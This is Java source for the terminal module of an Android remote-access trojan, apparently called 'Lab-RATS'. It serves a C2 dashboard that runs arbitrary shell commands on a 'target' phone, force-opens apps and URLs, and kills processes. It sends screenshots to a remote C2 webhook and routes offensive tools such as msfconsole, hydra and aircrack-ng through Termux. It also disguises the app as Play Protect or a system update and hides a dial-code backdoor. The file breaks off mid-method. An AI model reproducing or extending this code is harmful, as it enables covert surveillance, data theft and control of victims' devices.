package com.labs.labrats.modules;

import android.app.PendingIntent;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;

import com.labs.labrats.BuildConfig;
import com.labs.labrats.C2_Uploader;
import com.labs.labrats.Constants;
import com.labs.labrats.FirebaseConfig;
import com.labs.labrats.IO_Persistence_Manager;
import com.labs.labrats.LabRatsWorker;
import com.labs.labrats.MainActivity;
import com.labs.labrats.StatusNotification;
import com.labs.labrats.SystemAnalytics;
import com.labs.labrats.WorkManager_Sync;

import java.io.File;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;

import fi.iki.elonen.NanoHTTPD.IHTTPSession;
import fi.iki.elonen.NanoHTTPD.Response;

public class TerminalModule extends BaseModule {

    private static String currentShellPath = "/sdcard";

    public TerminalModule(Context context, FirebaseConfig server) {
        super(context, server);
    }

    public Response handleRequest(IHTTPSession session) {
        String uri = session.getUri();
        Map<String, String> params = session.getParms();

        if (uri.equals("/") || uri.equals("/terminal") || uri.isEmpty()) {
            return serveHome(session);
        } else if (uri.equals("/terminal/targets")) {
            return serveTargets();
        } else if (uri.equals("/terminal/restart")) {
            return restartServer();
        } else if (uri.equals("/terminal/clear-logs")) {
            return clearLogs();
        } else if (uri.equals("/terminal/logs")) {
            return serveLogs(params);
        } else if (uri.equals("/device/shell")) {
            return handleShell(params);
        }
        return null;
    }

    private Response serveHome(IHTTPSession session) {
        WorkManager_Sync.notifyOperatorActivity();
        String sessionId = FirebaseConfig.getSessionId();

        StringBuilder html = new StringBuilder(getHeader(session.getUri()));
        
        // Status Monitor Card
        html.append("<div class=\"card\">");
        String snifferStatus = StatusNotification.isServiceRunning() ? 
            "<span style=\"color:var(--neon-green); font-size:0.7rem; vertical-align:middle;\">INTEL_ACTIVE</span>" :
            "<span style=\"color:var(--danger); font-size:0.7rem; vertical-align:middle;\">INTEL_OFFLINE</span>";
        html.append("<h2 style=\"margin:0; letter-spacing:1px; line-height:1.2; text-align: left; font-size: 1.6rem;\">SYSTEM_MONITOR ").append(snifferStatus).append("</h2>");
        html.append("<div style=\"border-bottom: 1px solid rgba(0, 242, 255, 0.3); margin: 20px 0 25px 0;\"></div>");

        html.append("<div style=\"margin-top: 15px;\">");
        html.append("<div style=\"display: flex; justify-content: space-between; align-items: center; margin-bottom: 12px;\">");
        html.append("<div style=\"font-size:0.8rem; opacity:0.5; font-family:monospace;\">SESSION_ID: ").append(sessionId).append("</div>");
        html.append("<button type=\"button\" onclick=\"refreshTargetsTable()\" class=\"btn btn-small\" style=\"margin:0; padding:6px 14px; font-size:0.65rem; border-color:var(--neon-cyan); color:var(--neon-cyan); background:#000 !important; border-radius: 10px;\">REFRESH TARGET</button>");
        html.append("</div>");

        // Connected Target Table inside System Monitor Card
        html.append("<div style=\"width: 100%; overflow-x: auto; -webkit-overflow-scrolling: touch; margin-top: 15px; margin-bottom: 10px; border-radius: 12px; border: 1px solid rgba(0, 242, 255, 0.25); background: rgba(0, 0, 0, 0.4); padding: 12px 15px; box-sizing: border-box;\">");
        html.append("<div style=\"font-size: 0.75rem; color: var(--neon-cyan); letter-spacing: 2px; font-weight: bold; text-transform: uppercase; margin-bottom: 12px; white-space: nowrap;\">CONNECTED TARGET <span style=\"color:#888; font-size:0.65rem; font-weight:normal;\">(LIVE AUTO-REFRESH 20s)</span></div>");

        html.append("<table style=\"width: 100%; border-collapse: separate; border-spacing: 0 4px; font-family: monospace; font-size: 0.75rem; text-align: left; white-space: nowrap;\">");
        html.append("<thead>");
        html.append("<tr style=\"color: var(--neon-cyan); text-transform: uppercase; font-size: 0.7rem; border-bottom: 1px solid rgba(0,242,255,0.2);\">");
        html.append("<th style=\"padding: 8px 10px; white-space: nowrap !important;\">DEVICE ID</th>");
        html.append("<th style=\"padding: 8px 10px; white-space: nowrap !important;\">MODEL</th>");
        html.append("<th style=\"padding: 8px 10px; white-space: nowrap !important;\">OS VERSION</th>");
        html.append("<th style=\"padding: 8px 10px; white-space: nowrap !important;\">BATTERY</th>");
        html.append("<th style=\"padding: 8px 10px; white-space: nowrap !important;\">ENDPOINT IP</th>");
        html.append("<th style=\"padding: 8px 10px; white-space: nowrap !important;\">STATUS</th>");
        html.append("<th style=\"padding: 8px 10px; white-space: nowrap !important;\">PROFILE</th>");
        html.append("<th style=\"padding: 8px 10px; white-space: nowrap !important;\">LAST CHECK-IN</th>");
        html.append("</tr>");
        html.append("</thead>");
        html.append("<tbody id=\"targets-table-body\">");
        html.append("<tr><td colspan=\"8\" style=\"padding: 15px; text-align: center; color: #888;\">Loading connected targets...</td></tr>");
        html.append("</tbody>");
        html.append("</table>");
        html.append("</div>");

        html.append("</div>");
        html.append("</div>"); // Close Status Monitor card

        boolean termuxInstalled = isAppInstalled("com.termux");
        String promptSymbol = "$";

        // --- SYSTEM ACTIVITY LOGS SECTION ---
        html.append("<div class=\"card\" style=\"border-left: 3px solid var(--neon-yellow);\">");
        html.append("<h2 style=\"color: var(--neon-yellow); text-align: left; margin-bottom: 25px; font-size: 1.15rem;\">ACTIVITY_LOGS <span class=\"info-trigger\" onclick=\"showInfo(event, 'ACTIVITY_LOGS', 'Real-time telemetry stream of background events and captured device actions.')\">INFO</span></h2>");
        html.append("<div id=\"log-terminal\" class=\"terminal-text\" style=\"height: 250px; overflow-y: auto; font-size: 0.7rem;\">");
        html.append("[LOADING_SYSTEM_LOGS...] Waiting for telemetry handshake...");
        html.append("</div>");
        html.append("<div style=\"margin-top: 15px; text-align: center;\">");
        html.append("<button onclick=\"clearSessionLogs()\" class=\"btn btn-small\" style=\"border-color: #333; color: #888;\">PURGE_SESSION_LOGS</button>");
        html.append("</div>");
        html.append("</div>");

        // --- REMOTE SHELL TERMINAL SECTION ---
        html.append("<div class=\"card\" style=\"border-left: 3px solid var(--neon-cyan);\">");
        html.append("<h2 style=\"color: var(--neon-cyan); text-align: left; margin-bottom: 25px; font-size: 1.15rem;\">REMOTE_SHELL <span class=\"info-trigger\" onclick=\"showInfo(event, 'REMOTE_SHELL', 'Interactive command-line interface for direct system execution.')\">INFO</span></h2>");
        html.append("<div style=\"background: #000; border-radius: 12px; border: 1px solid rgba(0, 242, 255, 0.2); overflow: hidden;\">");
        html.append("<div id=\"termux-uplink\" style=\"color: var(--neon-yellow); padding: 10px 20px 0 20px; font-size: 0.75rem; font-family: 'JetBrains Mono', monospace; display: ").append(termuxInstalled ? "block" : "none").append(";\">[UPLINK] Termux bridge available.</div>");
        html.append("<div id=\"shell-output\" style=\"padding: 20px; font-size: 0.75rem; color: var(--terminal-green); line-height: 1.6; font-family: 'JetBrains Mono', monospace; height: 250px; overflow-y: auto;\">");
        html.append("<div>[STABILITY_OS] Initializing remote session...</div>");
        html.append("<div>[UPLINK] Active path: ").append(escapeHtml(currentShellPath)).append("</div>");
        html.append("<div style=\"opacity: 0.5; margin-top: 5px;\">Type 'help' for command list</div>");
        html.append("</div>");
        html.append("<div style=\"border-top: 1px solid rgba(0, 242, 255, 0.1); padding: 10px; display: flex; align-items: center; background: rgba(0,0,0,0.5);\">");
        html.append("<span id=\"terminal-prompt\" style=\"color: var(--terminal-green); font-family: 'JetBrains Mono', monospace; font-size: 0.75rem; margin-right: 10px; white-space: nowrap;\">user@Android:").append(escapeHtml(currentShellPath)).append(promptSymbol).append("</span>");
        html.append("<input id=\"shell-cmd\" type=\"text\" autocapitalize=\"none\" autocorrect=\"off\" autocomplete=\"off\" spellcheck=\"false\" placeholder=\"enter command...\" style=\"background: transparent !important; border: none !important; border-color: transparent !important; outline: none !important; box-shadow: none !important; color: #fff; font-family: 'JetBrains Mono', monospace; font-size: 0.75rem; flex-grow: 1; padding: 5px 0;\">");
        html.append("</div>");
        html.append("</div>");
        html.append("<div class=\"terminal-input-wrap\" style=\"margin-top: 15px; display: flex; justify-content: center; gap: 10px; flex-wrap: wrap;\">");
        html.append("<button onclick=\"executeShell()\" class=\"btn btn-small\" style=\"border-color: var(--neon-green); color: var(--neon-green); background: rgba(57, 255, 20, 0.08); margin:0;\">EXECUTE</button>");
        html.append("<button onclick=\"document.getElementById('shell-output').innerHTML=''\" class=\"btn btn-small\" style=\"border-color: #333; color: #888; margin:0;\">CLEAR_SCREEN</button>");
        html.append("</div>");
        html.append("<div style=\"display:flex; gap:8px; flex-wrap:wrap; justify-content:center; margin-top:15px; width:100%;\">");
        html.append("<button onclick=\"sendQuickCmd('sysinfo')\" class=\"btn btn-small\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); margin:0;\">DEVICE INFO</button>");
        html.append("<button onclick=\"sendQuickCmd('pm list packages -3')\" class=\"btn btn-small\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); margin:0;\">INSTALLED APPS</button>");
        html.append("<button onclick=\"sendQuickCmd('df -h /data /sdcard')\" class=\"btn btn-small\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); margin:0;\">DISK STORAGE</button>");
        html.append("<button onclick=\"sendQuickCmd('ip addr show || ifconfig')\" class=\"btn btn-small\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); margin:0;\">IP CONFIG</button>");
        html.append("<button onclick=\"sendQuickCmd('ps -ef || ps')\" class=\"btn btn-small\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); margin:0;\">ACTIVE PROCESSES</button>");
        html.append("</div>");
        html.append("<script>function sendQuickCmd(cmd){ const el=document.getElementById('shell-cmd'); if(el){ el.value=cmd; executeShell(); } }</script>");
        html.append("</div>");

        // --- DEVICE COMMANDS CARD ---
        html.append("<div class=\"card\" style=\"border-left: 3px solid var(--neon-green);\">");
        html.append("<h2 style=\"color: var(--neon-green); text-align: left; margin-bottom: 25px; font-size: 1.15rem;\">DEVICE_COMMANDS <span class=\"info-trigger\" onclick=\"showInfo(event, 'DEVICE_COMMANDS', 'Execute tactical system overrides and device interactions.')\">INFO</span></h2>");
        
        html.append("<style>");
        html.append("  .device-commands-grid { display: grid; grid-template-columns: 1fr 1fr; gap: 20px 25px; width: 100%; box-sizing: border-box; }");
        html.append("  .device-cmd-input-group { display: flex; align-items: center; gap: 10px; width: 100%; min-width: 0; box-sizing: border-box; }");
        html.append("  .device-cmd-input-group select, .device-cmd-input-group input { flex: 1 1 0 !important; min-width: 0 !important; width: 0 !important; height: 38px !important; box-sizing: border-box !important; text-overflow: ellipsis !important; overflow: hidden !important; border-radius: 8px !important; padding: 0 10px !important; font-size: 0.75rem !important; }");
        html.append("  .device-cmd-btn { flex: 0 0 115px !important; width: 115px !important; min-width: 115px !important; max-width: 115px !important; height: 38px !important; min-height: 38px !important; max-height: 38px !important; margin: 0 !important; padding: 0 !important; text-align: center !important; font-size: 0.68rem !important; display: inline-flex !important; align-items: center !important; justify-content: center !important; line-height: 1 !important; border-radius: 8px !important; }");
        html.append("  @media (max-width: 960px) { .device-commands-grid { grid-template-columns: 1fr !important; } }");
        html.append("</style>");
        
        html.append("<div class=\"device-commands-grid\">");

        // Row 1 - Left: Device Sound Setting
        html.append("<div>");
        html.append("<div class=\"info-label\" style=\"text-align: left; color: var(--neon-green); font-size: 0.8rem;\">DEVICE_SOUND_SETTING</div>");
        html.append("<div class=\"device-cmd-input-group\">");
        html.append("<select id=\"device-cmd-selector\" style=\"background: rgba(4, 8, 12, 0.62); backdrop-filter: blur(5px); border: 1px solid var(--neon-green); color: #fff; outline: none; font-family: monospace;\">");
        html.append("<option value=\"vibrate\">VIBRATE_DEVICE</option>");
        html.append("<option value=\"max-volume\">MAXIMIZE_VOLUME</option>");
        html.append("<option value=\"silent-mode\">SILENT_MODE</option>");
        html.append("</select>");
        html.append("<button onclick=\"deviceCmd(document.getElementById('device-cmd-selector').value)\" class=\"btn device-cmd-btn\" style=\"border-color: var(--neon-green); color: var(--neon-green); background: rgba(57, 255, 20, 0.05);\">EXECUTE</button>");
        html.append("</div></div>");

        // Row 1 - Right: Flashlight Mode & Strobe
        html.append("<div>");
        html.append("<div class=\"info-label\" style=\"text-align: left; color: var(--neon-yellow); font-size: 0.8rem;\">FLASHLIGHT_MODE</div>");
        html.append("<div class=\"device-cmd-input-group\">");
        html.append("<select id=\"flashlight-mode-selector\" style=\"background: rgba(4, 8, 12, 0.62); backdrop-filter: blur(5px); border: 1px solid var(--neon-yellow); color: #fff; outline: none; font-family: monospace;\">");
        html.append("<option value=\"torch_on\">TORCH_ON</option>");
        html.append("<option value=\"off\">TORCH_OFF</option>");
        html.append("<option value=\"strobe_fast\">STROBE_FAST (100ms)</option>");
        html.append("<option value=\"strobe_slow\">STROBE_SLOW (400ms)</option>");
        html.append("<option value=\"sos_pattern\">SOS_PATTERN (MORSE)</option>");
        html.append("</select>");
        html.append("<button onclick=\"fetch('/device/flashlight?mode=' + document.getElementById('flashlight-mode-selector').value)\" class=\"btn device-cmd-btn\" style=\"border-color: var(--neon-yellow); color: var(--neon-yellow); background: rgba(255, 255, 0, 0.05);\">TOGGLE</button>");
        html.append("</div></div>");

        // Row 2 - Left: Force Open App
        html.append("<div>");
        html.append("<div class=\"info-label\" style=\"text-align: left; color: var(--neon-cyan); font-size: 0.8rem;\">FORCE_OPEN_APP</div>");
        html.append("<div class=\"device-cmd-input-group\">");
        html.append("<select id=\"app-selector\" style=\"background: rgba(4, 8, 12, 0.62); backdrop-filter: blur(5px); border: 1px solid var(--neon-cyan); color: #fff; outline: none; font-family: monospace;\">");
        html.append("<option value=\"\" style=\"background:#000;\">Select App...</option>");
        for (FirebaseConfig.AppEntry app : server.getLaunchableAppsProxy()) {
            html.append("<option value=\"").append(app.packageName).append("\">").append(escapeHtml(app.name)).append("</option>");
        }
        html.append("</select>");
        html.append("<button onclick=\"openApp()\" class=\"btn device-cmd-btn\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05);\">OPEN_APP</button>");
        html.append("</div></div>");

        // Row 2 - Right: Force Open URL
        html.append("<div>");
        html.append("<div class=\"info-label\" style=\"text-align: left; color: var(--neon-cyan); font-size: 0.8rem;\">FORCE_OPEN_URL</div>");
        html.append("<div class=\"device-cmd-input-group\">");
        html.append("<input id=\"target-url\" type=\"text\" placeholder=\"https://example.com\" style=\"background: rgba(4, 8, 12, 0.62); backdrop-filter: blur(5px); border: 1px solid var(--neon-cyan); color: #fff; outline: none; font-family: monospace;\">");
        html.append("<button onclick=\"openUrl()\" class=\"btn device-cmd-btn\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05);\">EXECUTE</button>");
        html.append("</div></div>");

        html.append("</div>"); // Close device-commands-grid
        html.append("</div>"); // Close DEVICE_COMMANDS card
        
        // --- STEALTH OPERATIONS CARD ---
        html.append("<div class=\"card\" style=\"border-left: 3px solid var(--neon-orange);\">");
        html.append("<h2 style=\"color: var(--neon-orange); font-size: 1.15rem; text-align: left;\">STEALTH_OPERATIONS <span class=\"info-trigger\" onclick=\"showInfo(event, 'STEALTH_OPERATIONS', 'Advanced application camouflage. Choose an identity to masquerade as a functional decoy. Use dial pad code &lt;b&gt;*#1337#&lt;/b&gt; or the hidden backdoor to restore access.')\">INFO</span></h2>");
        
        html.append("<div style=\"display: flex; flex-direction: column; align-items: flex-start;\">");
        html.append("<div style=\"width: 100%; max-width: 720px;\">");
        html.append("<div class=\"flex-row-pc\" style=\"justify-content: flex-start; gap: 10px; align-items: center; flex-wrap: wrap;\">");
        html.append("<select id=\"stealth-type\" style=\"background: rgba(4, 8, 12, 0.62); backdrop-filter: blur(5px); border:1px solid var(--neon-orange); color:#fff; padding:0 10px; border-radius:8px; outline:none; font-family:monospace; width: 260px; height: 38px !important;\">");
        html.append("<option value=\"settings\">Play Protect (Google Shield)</option>");
        html.append("<option value=\"calc\">Calculator</option>");
        html.append("<option value=\"weather\">Weather</option>");
        html.append("<option value=\"update\">System Update</option>");
        html.append("<option value=\"smarttutor\">Smart Tutor (Samsung Remote Care)</option>");
        html.append("<option value=\"logo\">Lab-RATS Logo (Unmasked)</option>");
        html.append("<option value=\"systemstability\">System Stability Service (Unmasked)</option>");
        html.append("</select>");
        html.append("<button onclick=\"toggleStealth()\" class=\"btn\" style=\"border-color: var(--neon-orange); color: var(--neon-orange); background: rgba(255, 157, 0, 0.05); padding: 0 15px; font-size: 0.72rem; width: auto !important; min-width: 160px; white-space: nowrap; text-align: center; margin: 0; display: inline-flex; align-items: center; justify-content: center; height: 38px !important; min-height: 38px !important; max-height: 38px !important; border-radius: 8px;\">INITIATE_STEALTH</button>");
        html.append("</div></div></div></div>");

        // --- CHANGE ACCESS KEY SECTION ---
        html.append("<div class=\"card\" style=\"border-left: 3px solid var(--neon-cyan);\">");
        html.append("<h2 style=\"color: var(--neon-cyan); text-align: left; margin-bottom: 25px; font-size: 1.15rem;\">SECURE_LOGIN <span class=\"info-trigger\" onclick=\"showInfo(event, 'SECURE_LOGIN', 'Update login passcode for C2 Dashboard.')\">INFO</span></h2>");
        html.append("<div style=\"display: flex; flex-direction: column; align-items: flex-start;\">");
        html.append("<div style=\"width: 100%; max-width: 720px;\">");
        html.append("<form action=\"/settings/password\" method=\"POST\" class=\"flex-row-pc\" style=\"justify-content: flex-start; gap: 10px; align-items: center; flex-wrap: wrap;\">");
        html.append("<input id=\"new_pass_input\" name=\"new_password\" type=\"password\" placeholder=\"ENTER NEW C2 PASSWORD\" style=\"background: rgba(4, 8, 12, 0.62); backdrop-filter: blur(5px); border: 1px solid var(--neon-cyan); color: #fff; padding: 0 10px; border-radius: 8px; outline: none; font-family: monospace; width: 260px; height: 38px !important;\">");
        html.append("<button type=\"submit\" class=\"btn\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); padding: 0 15px; font-size: 0.72rem; width: auto !important; min-width: 160px; white-space: nowrap; text-align: center; margin: 0; display: inline-flex; align-items: center; justify-content: center; height: 38px !important; min-height: 38px !important; max-height: 38px !important; border-radius: 8px;\">UPDATE_PASSWORD</button>");
        html.append("</form></div></div></div>");

        // --- DANGER ZONE SECTION ---
        html.append("<div class=\"card\" style=\"border-left: 3px solid var(--danger);\">");
        html.append("<h2 style=\"color: var(--danger); text-align: left; margin-bottom: 25px; font-size: 1.15rem;\">DANGER_ZONE <span class=\"info-trigger\" onclick=\"showInfo(event, 'DANGER_ZONE', 'Critical system overrides for service termination and data sanitization.')\">INFO</span></h2>");
        html.append("<div style=\"display: grid; grid-template-columns: repeat(auto-fit, minmax(180px, 1fr)); gap: 12px;\">");
        html.append("<button onclick=\"deviceCmd('terminate')\" class=\"btn btn-small\" style=\"border-color: var(--danger); color: var(--danger); margin:0;\">&#128683; TERMINATE_UPLINK</button>");
        html.append("<button onclick=\"restartServer()\" class=\"btn btn-small\" style=\"border-color: var(--neon-yellow); color: var(--neon-yellow); margin:0;\">&#128260; RESTART_SERVER</button>");
        html.append("<button onclick=\"selfDestruct()\" class=\"btn btn-small\" style=\"border-color: var(--danger); color: var(--danger); background: rgba(255, 49, 49, 0.1); margin:0;\">&#9763; SELF_DESTRUCT</button>");
        html.append("</div></div>");

        html.append(getFooter());
        return server.serveGzippedProxy(session, "text/html", html.toString());
    }

    private Response restartServer() {
        FirebaseConfig.logActivity("SECURITY_MAINTENANCE: Initiating remote service restart...");
        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            Intent intent = new Intent(context, WorkManager_Sync.class);
            intent.setAction(Constants.ACTION_STOP_CORE);
            context.startService(intent);
        }, 1500);
        return newResponse(Response.Status.OK, "application/json", "{\"success\": true}");
    }

    private Response clearLogs() {
        FirebaseConfig.clearSystemLogs();
        FirebaseConfig.logActivity("SYSTEM_MAINTENANCE: Session logs cleared");
        return newResponse(Response.Status.OK, "application/json", "{\"success\": true}");
    }

    private Response serveTargets() {
        try {
            org.json.JSONObject obj = new org.json.JSONObject();

            String deviceId = context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE).getString("device_alias", "samsung");
            if (deviceId.isEmpty()) deviceId = "samsung";

            String model = Build.MODEL != null ? Build.MODEL : "SM-F766W";
            String osVersion = "Android " + Build.VERSION.RELEASE;

            int batteryLevel = 100;
            try {
                android.os.BatteryManager bm = (android.os.BatteryManager) context.getSystemService(Context.BATTERY_SERVICE);
                if (bm != null) {
                    batteryLevel = bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY);
                }
            } catch (Exception ignored) {}
            String battery = batteryLevel + "%";

            String ip = MainActivity.getLocalIpAddress();
            String port = String.valueOf(server != null ? server.getListeningPort() : 9191);
            String endpointIp = (ip != null ? ip : "127.0.0.1") + ":" + port;

            String status = "ONLINE"; // Embedded HTTP server is active and serving requests

            boolean isStealth = SystemAnalytics.isStealthEnabled(context);
            String profile = isStealth ? "STEALTH" : "NORMAL";

            String lastCheckIn = new java.text.SimpleDateFormat("M/d/yyyy, h:mm:ss a", java.util.Locale.US).format(new java.util.Date());

            org.json.JSONArray list = new org.json.JSONArray();
            org.json.JSONObject dev = new org.json.JSONObject();
            dev.put("deviceId", deviceId);
            dev.put("model", model);
            dev.put("osVersion", osVersion);
            dev.put("battery", battery);
            dev.put("endpointIp", endpointIp);
            dev.put("status", status);
            dev.put("profile", profile);
            dev.put("lastCheckIn", lastCheckIn);
            list.put(dev);

            obj.put("success", true);
            obj.put("targets", list);
            return newResponse(Response.Status.OK, "application/json", obj.toString());
        } catch (Exception e) {
            return newResponse(Response.Status.OK, "application/json", "{\"success\": false}");
        }
    }

    private Response serveLogs(Map<String, String> params) {
        int since = 0;
        try {
            if (params.containsKey("since")) since = Integer.parseInt(params.get("since"));
        } catch (Exception ignored) {}
        
        return newResponse(Response.Status.OK, "application/json", FirebaseConfig.getLogsJson(since));
    }

    private Response handleShell(Map<String, String> params) {
        String cmd = params.get("cmd");
        boolean termuxAvailable = isAppInstalled("com.termux");
        String shellResult = executeShell(cmd);
        
        try {
            org.json.JSONObject resultObj = new org.json.JSONObject();
            resultObj.put("output", shellResult);
            resultObj.put("termux_available", termuxAvailable);
            resultObj.put("current_path", currentShellPath);
            return newResponse(Response.Status.OK, "application/json", resultObj.toString());
        } catch (Exception e) {
            return newResponse(Response.Status.OK, "application/json", "{\"output\": \"JSON Error\", \"termux_available\": false, \"current_path\": \"/sdcard\"}");
        }
    }

    private boolean isAppInstalled(String packageName) {
        try {
            context.getPackageManager().getPackageInfo(packageName, 0);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    private String executeShell(String command) {
        if (command == null || command.trim().isEmpty()) return "";
        String trimmedCmd = command.trim();

        try {
            if (trimmedCmd.equalsIgnoreCase("clear") || trimmedCmd.equalsIgnoreCase("cls")) {
                return "__CLEAR_SCREEN__";
            }

            if (trimmedCmd.equalsIgnoreCase("exit")) {
                return "exit";
            }

            if (trimmedCmd.equalsIgnoreCase("help") || trimmedCmd.equalsIgnoreCase("-h")) {
                return "AVAILABLE_COMMANDS:\n\n" +
                       "  File Operations:\n" +
                       "    cd [path]             - Change directory (e.g. cd /sdcard, cd ..)\n" +
                       "    ls [-la]              - List files in current directory\n" +
                       "    pwd                   - Print current directory path\n" +
                       "    cat [file]            - View file contents\n" +
                       "    cp [src] [dest]       - Copy file or directory\n" +
                       "    mv [src] [dest]       - Move or rename file/directory\n" +
                       "    rm [file]             - Remove file or directory\n" +
                       "    mkdir [dir]           - Create directory\n" +
                       "    touch [file]          - Create empty file\n" +
                       "    find [dir] -name [p]  - Search files by name pattern\n\n" +
                       "  Process & Memory:\n" +
                       "    ps [-A]               - List running processes\n" +
                       "    ps-kill [pid/pkg]     - Terminate process by PID or package name\n" +
                       "    top -n 1              - Real-time process resource usage\n" +
                       "    free -h               - View RAM / memory usage summary\n" +
                       "    uptime                - System uptime and load average\n\n" +
                       "  System Diagnostics:\n" +
                       "    sysinfo               - Aggregate hardware & software overview\n" +
                       "    battery-status        - View detailed battery & power metrics\n" +
                       "    net-info / wifi-info  - Detailed IP, gateway & WiFi diagnostics\n" +
                       "    ping [host]           - ICMP latency test (default: 8.8.8.8)\n" +
                       "    screencap [path.png]  - Capture screen image to device storage\n" +
                       "    open-url [https://...]- Open web URL in default browser\n" +
                       "    getprop [prop]        - View system properties\n" +
                       "    df -h                 - Disk space / partition usage\n" +
                       "    whoami / id           - Current user identity & UID/GID info\n" +
                       "    uname -a              - Linux kernel version & architecture\n" +
                       "    logcat -d             - Dump recent system logs\n\n" +
                       "  Package Tools:\n" +
                       "    app-list [3/sys/all]  - List user (3), system (sys) or all packages\n" +
                       "    pm path [pkg]         - Get APK installation path for package\n" +
                       "    am start -n [comp]    - Launch activity / component\n\n" +
                       "  Termux Bridge:\n" +
                       "    termux [cmd]          - Route command through Termux bridge\n" +
                       "    termux-fix-mirrors    - Fix Termux repository & mirror setup\n\n" +
                       "  Terminal Controls:\n" +
                       "    clear / cls           - Clear terminal screen\n" +
                       "    help / -h             - Show this help menu\n\n" +
                       "CURRENT_PATH: " + currentShellPath;
            }

            if (trimmedCmd.equalsIgnoreCase("ps")) {
                String res = executeShellProcess("ps -A");
                if (res.contains("invalid") || res.contains("not found") || res.trim().isEmpty() || res.contains("[Command executed with no output]")) {
                    res = executeShellProcess("ps");
                }
                return res;
            }

            if (trimmedCmd.equals("free") || trimmedCmd.startsWith("free ")) {
                String res = executeShellProcess(trimmedCmd);
                if (res.contains("not found") || res.contains("Permission denied") || res.trim().isEmpty() || res.contains("[Command executed with no output]")) {
                    return executeShellProcess("cat /proc/meminfo | head -n 12");
                }
                return res;
            }

            if (trimmedCmd.equalsIgnoreCase("sysinfo")) {
                return "SYSTEM_OVERVIEW:\n" +
                       "  Manufacturer: " + android.os.Build.MANUFACTURER + "\n" +
                       "  Model: " + android.os.Build.MODEL + "\n" +
                       "  Android Ver: " + android.os.Build.VERSION.RELEASE + " (API " + android.os.Build.VERSION.SDK_INT + ")\n" +
                       "  Current Path: " + currentShellPath + "\n" +
                       "  Session User: u0_a" + (android.os.Process.myUid() - 10000) + " (UID: " + android.os.Process.myUid() + ")\n" +
                       "  Architecture: " + System.getProperty("os.arch");
            }

            if (trimmedCmd.equalsIgnoreCase("pwd")) {
                return currentShellPath;
            }

            if (trimmedCmd.equalsIgnoreCase("termux-fix-mirrors")) {
                return executeShell("termux mkdir -p /data/data/com.termux/files/usr/etc/apt && echo \"deb https://packages.termux.dev/apt/termux-main stable main\" > /data/data/com.termux/files/usr/etc/apt/sources.list && apt update");
            }

            if (trimmedCmd.startsWith("ping ") || trimmedCmd.equalsIgnoreCase("ping")) {
                String host = trimmedCmd.length() > 5 ? trimmedCmd.substring(5).trim() : "8.8.8.8";
                if (!host.contains("-c")) host = "-c 4 " + host;
                return executeShellProcess("ping " + host);
            }

            if (trimmedCmd.equalsIgnoreCase("battery") || trimmedCmd.equalsIgnoreCase("battery-status")) {
                return executeShellProcess("dumpsys battery");
            }

            if (trimmedCmd.startsWith("open-url ")) {
                String targetUrl = trimmedCmd.substring(9).trim();
                if (!targetUrl.startsWith("http://") && !targetUrl.startsWith("https://")) {
                    targetUrl = "https://" + targetUrl;
                }
                return executeShellProcess("am start -a android.intent.action.VIEW -d \"" + targetUrl + "\"");
            }

            if (trimmedCmd.startsWith("app-list") || trimmedCmd.startsWith("apps")) {
                String arg = trimmedCmd.contains(" ") ? trimmedCmd.substring(trimmedCmd.indexOf(' ')).trim() : "3";
                if ("3".equals(arg) || "user".equalsIgnoreCase(arg)) {
                    return executeShellProcess("pm list packages -3");
                } else if ("sys".equalsIgnoreCase(arg) || "system".equalsIgnoreCase(arg)) {
                    return executeShellProcess("pm list packages -s");
                } else {
                    return executeShellProcess("pm list packages");
                }
            }

            if (trimmedCmd.startsWith("ps-kill ")) {
                String target = trimmedCmd.substring(8).trim();
                if (target.matches("\\d+")) {
                    return executeShellProcess("kill -9 " + target);
                } else {
                    return executeShellProcess("am force-stop " + target);
                }
            }

            if (trimmedCmd.startsWith("screencap") || trimmedCmd.startsWith("screenshot")) {
                String path = trimmedCmd.contains(" ") ? trimmedCmd.substring(trimmedCmd.indexOf(' ')).trim() : "/sdcard/Download/screen_" + System.currentTimeMillis() + ".png";
                String res = executeShellProcess("screencap -p " + path);
                File imgFile = new File(path);
                if (imgFile.exists() && imgFile.length() > 0) {
                    String c2Url = BuildConfig.WEBHOOK_URL;
                    if (c2Url != null && !c2Url.trim().isEmpty()) {
                        C2_Uploader.uploadFile(context, imgFile);
                        return res + "\n[Screenshot saved to " + path + " & dispatched to Remote C2 Uplink]";
                    }
                }
                return res + "\n[Screenshot saved to " + path + "]";
            }

            if (trimmedCmd.equalsIgnoreCase("net-info") || trimmedCmd.equalsIgnoreCase("wifi-info")) {
                return getNetworkInterfaceConfig();
            }

            if (trimmedCmd.startsWith("termux ") || 
               (isAppInstalled("com.termux") && (
                   trimmedCmd.startsWith("pkg ") || trimmedCmd.equals("pkg") ||
                   trimmedCmd.startsWith("apt ") || trimmedCmd.equals("apt") ||
                   trimmedCmd.startsWith("pip ") || trimmedCmd.equals("pip") ||
                   trimmedCmd.startsWith("python ") || trimmedCmd.equals("python") ||
                   trimmedCmd.startsWith("nmap ") || trimmedCmd.equals("nmap") ||
                   trimmedCmd.startsWith("dpkg ") || trimmedCmd.equals("dpkg") ||
                   trimmedCmd.startsWith("msfconsole") ||
                   trimmedCmd.startsWith("sqlmap") ||
                   trimmedCmd.startsWith("hydra") ||
                   trimmedCmd.startsWith("wifite") ||
                   trimmedCmd.startsWith("aircrack-ng")
               ))) {
                
                if (!isAppInstalled("com.termux")) return "Error: Termux is not installed on this device.";
                
                String termuxCmd = trimmedCmd;
